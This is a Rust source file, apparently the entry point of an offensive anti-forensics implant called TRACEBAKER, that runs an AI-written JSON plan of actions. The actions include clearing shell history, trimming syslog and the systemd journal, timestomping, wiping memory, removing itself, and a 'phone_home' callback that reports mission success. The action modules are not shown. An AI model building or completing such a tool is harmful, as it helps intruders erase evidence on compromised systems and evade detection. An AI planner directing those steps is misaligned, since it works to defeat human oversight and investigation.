// cub: entry. Parse plan, dispatch actions, exit. No business logic.
mod proto;
mod actions; 
use std::env;
use std::fs;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 2 {
        eprintln!("Usage: baker <path_to_plan.json>");
        std::process::exit(1);
    }

    let plan_path = &args[1];
    let file_content = fs::read_to_string(plan_path).expect("Failed to read plan file");
    let plan: proto::Plan = serde_json::from_str(&file_content).expect("Failed to parse JSON");

    println!("--- TRACEBAKER PAYLOAD ---");
    println!("AI Reasoning: {}", plan.reasoning);
    println!("Estimated Time: {} ms", plan.estimated_ms);
    println!("Skipped Actions: {:?}", plan.skip);
    
    // We start by assuming everything will succeed.
    // If any action returns an Err, we flip this to false.
    let mut overall_success = true;

    // Execute the actions in the order the AI specified
    for action in &plan.actions {
        match action.as_str() {
            
            "clear_history" => {
                // Assuming you updated history.rs to return Result<(), String>
                if let Err(e) = actions::history::execute() {
                    println!("[!] clear_history failed: {}", e);
                    overall_success = false;
                }
            }
            
            "selfremove" => {
                // If you update selfremove to return a Result later, 
                // you can wrap it in an if-let block here too.
                actions::selfremove::execute();
            }
            
            "trim_syslog" => actions::logs::trim_syslog(),
            "trim_journal" => actions::logs::trim_journal(),
            "timestomp" => actions::timestomp::execute(),
            "wipe_memory" => actions::memory::execute(),
            
            "phone_home" => {
                // We pass the current status of the mission to the callback
                actions::phone_home::execute(overall_success);
            }
            
            _ => println!("[!] Action '{}' not implemented yet.", action),
        }
    }
    
    println!("Success. Exiting.");
}